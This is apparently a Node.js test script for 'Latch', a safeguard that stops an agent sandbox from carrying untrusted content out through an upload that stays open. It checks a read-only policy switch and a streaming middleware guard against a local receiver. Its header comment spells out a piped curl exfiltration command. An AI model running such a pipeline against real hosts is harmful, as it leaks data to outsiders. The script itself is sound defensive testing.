// An upload that is still open when the sandbox reads something untrusted. Started while changes are
// on, it could carry a stranger's words out afterwards (`curl strangers | curl -T - somewhere`). Two
// ways to stop that, both checked here with real uploads from a second sandbox to this computer:
//   plugin   Latch switches the sandbox to a read-only policy, and waits for OpenShell to confirm it
//   guard    Latch's middleware watches the upload as it streams, and stops it before the last byte;
//            it can't look inside a compressed one, so it refuses that from the start
//   node bench/open-upload.mjs plugin|guard --openshell <path> --image <a local image with curl>
// `guard` needs Latch's middleware running and registered as `latch` (SETUP.md, "The guard"). It
// deletes the sandbox it made at the end, and touches no other.
import { createServer } from 'node:http';
import { execFile } from 'node:child_process';
import { promisify } from 'node:util';
import { mkdirSync, mkdtempSync, readFileSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import YAML from '../plugin/node_modules/yaml/dist/index.js';
import { guardPolicy, pickForGuard, rulesOf } from '../plugin/lib/init-policies.mjs';

const run = promisify(execFile), root = new URL('..', import.meta.url).pathname, NAME = 'latch-upload-check', PORT = 8799, HERE = `http://host.openshell.internal:${PORT}`, mode = process.argv[2];
const opt = (n, d) => { const i = process.argv.indexOf(`--${n}`); return i > 0 ? process.argv[i + 1] : d; }, sleep = (ms) => new Promise((r) => setTimeout(r, ms));
if (!['plugin', 'guard'].includes(mode)) { console.error('plugin or guard?'); process.exit(2); }
const osh = async (args, ms = 90_000) => { try { const r = await run(opt('openshell', 'openshell'), args, { timeout: ms, env: { ...process.env, OPENSHELL_COLOR: 'never' } }); return { ok: true, text: r.stdout + r.stderr }; } catch (e) { return { ok: false, text: `${e.stdout ?? ''}${e.stderr ?? e.message}` }; } };
const inside = (...args) => osh(['sandbox', 'exec', NAME, '--', ...args]), get = async (path) => { const t = (await inside('curl', '-sS', '-m', '15', '-w', '\n%{http_code}', `${HERE}${path}`)).text; return { http: t.trim().split('\n').at(-1), said: /latch_\w+/.exec(t)?.[0] ?? null, at: Date.now() }; };

// The receiving end: when each upload's last byte arrived, and whether it was ever finished.
let up = null; const server = createServer((q, r) => { if (q.url !== '/up') return r.end('ok\n'); up = { bytes: 0, text: '', last: null, end: null }; const u = up; q.on('data', (d) => { u.bytes += d.length; u.text += d; u.last = Date.now(); }); q.on('end', () => { u.end = 'finished'; r.end('ok\n'); }); q.on('close', () => { u.end ??= 'cut off'; }); q.on('error', () => {}); });
await new Promise((ok) => server.listen(PORT, '0.0.0.0', ok));

const dir = mkdtempSync(join(tmpdir(), 'latch-upload-')), family = YAML.parse(readFileSync(`${root}policy/family.yaml`, 'utf8')), net = Object.values(family.network_policies)[0], allow = (method, path) => ({ allow: { method, path } });
const policy = (name, rules) => { const doc = { ...family, network_policies: { here: { binaries: net.binaries, endpoints: [{ host: 'host.openshell.internal', port: PORT, protocol: 'rest', enforcement: 'enforce', rules }] } } }, file = join(dir, `${name}.yaml`); return { file, doc, save: (d = doc) => writeFileSync(file, YAML.stringify(d)) }; };
const task = policy('task', [allow('POST', '/up'), allow('GET', '/ok')]), read = policy('read-only', [allow('GET', '/ok'), allow('GET', '/stranger')]), both = policy('both', [allow('POST', '/up'), allow('GET', '/ok'), allow('GET', '/stranger')]);
task.save(); read.save(); { const p = pickForGuard(rulesOf(both.doc), [`host.openshell.internal:${PORT}/stranger`]); both.save(guardPolicy(both.doc, p.untrusted, { parts: p.parts }).policy); }
const set = async (p) => { const r = await osh(['policy', 'set', NAME, '--policy', p.file, '--wait']); if (!r.ok) throw new Error(r.text); }, reset = () => run(process.execPath, [`${root}plugin/latch.mjs`, 'reset', NAME, '--openshell', opt('openshell', 'openshell')]);
const out = { at: new Date().toISOString(), openshell: (await osh(['--version'])).text.trim(), mode, uploads: [] }; let bad = false;
try {
  const made = await osh(['sandbox', 'create', '--name', NAME, '--from', opt('image', 'clawmas-sandbox:dev'), '--policy', mode === 'plugin' ? task.file : both.file, '--detach', '--', 'sleep', '3600'], 180_000);
  for (let i = 0; ; i++) { if (new RegExp(`^${NAME}\\s.*Ready\\s*$`, 'm').test((await osh(['sandbox', 'list'])).text)) break; if (i === 59) throw new Error(`the sandbox did not start: ${made.text.trim().slice(0, 300)}`); await sleep(1000); }
  // A slow upload: one short line every tenth of a second. The stranger's words would come last.
  const upload = (n, header) => inside('sh', '-c', `(i=0; while [ $i -lt ${n} ]; do i=$((i+1)); echo part-$i; sleep 0.1; done; echo LAST) | curl -sS -m 60 -N -T - -X POST ${header ? `-H '${header}'` : ''} -w '\\n%{http_code}' ${HERE}/up`);
  const note = (kind, untrustedRead, ok, text, more) => { if (!ok) bad = true; console.log(`${ok ? 'as expected' : 'NOT AS EXPECTED'}: ${kind}, ${text}`); out.uploads.push({ kind, untrustedRead, asExpected: ok, end: up?.end ?? null, bytes: up?.bytes ?? 0, last: up?.text.includes('LAST') ?? false, ...more }); };
  for (const [kind, header] of [['plain', null], ['compressed', 'content-encoding: gzip']]) {
    // The guard can't look inside a compressed upload, so it refuses one from the start.
    const never = mode === 'guard' && header; up = null; if (mode === 'plugin') await set(task); else await reset();
    { const said = (await upload(20, header)).text; note(kind, false, never ? !up && /latch_compressed_upload/.test(said) : up?.end === 'finished' && up.text.includes('LAST'), `nothing untrusted read: ${up?.end ?? 'never arrived'} (${/latch_\w+/.exec(said)?.[0] ?? said.trim().split('\n').at(-1)})`); }
    if (never) continue;
    up = null; if (mode === 'guard') await reset(); const p = upload(150, header); await sleep(2500);
    let safe; if (mode === 'plugin') { await set(read); safe = Date.now(); }
    const first = await get('/stranger'); safe ??= first.at; const said = (await p).text.trim().split('\n').at(-1).slice(0, 120), after = up?.last ? up.last - safe : null;
    // The untrusted read has to happen, and no byte of the upload may arrive once it has.
    note(kind, true, first.http === '200' && up?.end === 'cut off' && after <= 0, `open while the stranger's page is read: ${up?.end ?? 'never arrived'}, last byte ${after === null ? '-' : `${Math.abs(after)} ms ${after <= 0 ? 'before' : 'AFTER'}`} ${mode === 'plugin' ? 'OpenShell confirmed read-only' : 'the page was read'}; curl: ${said}`, { lastByteAfterMs: after });
  }
} finally { if (mode === 'guard') await reset().catch(() => {}); const d = await osh(['sandbox', 'delete', NAME]); console.log(d.ok ? 'sandbox deleted' : `could not delete ${NAME}`); server.close(); }
mkdirSync(`${root}recordings`, { recursive: true }); writeFileSync(`${root}recordings/open-upload-${mode}.json`, JSON.stringify(out, null, 1));
console.log(bad ? 'NOT as expected' : 'all as expected'); process.exit(bad ? 1 : 0);
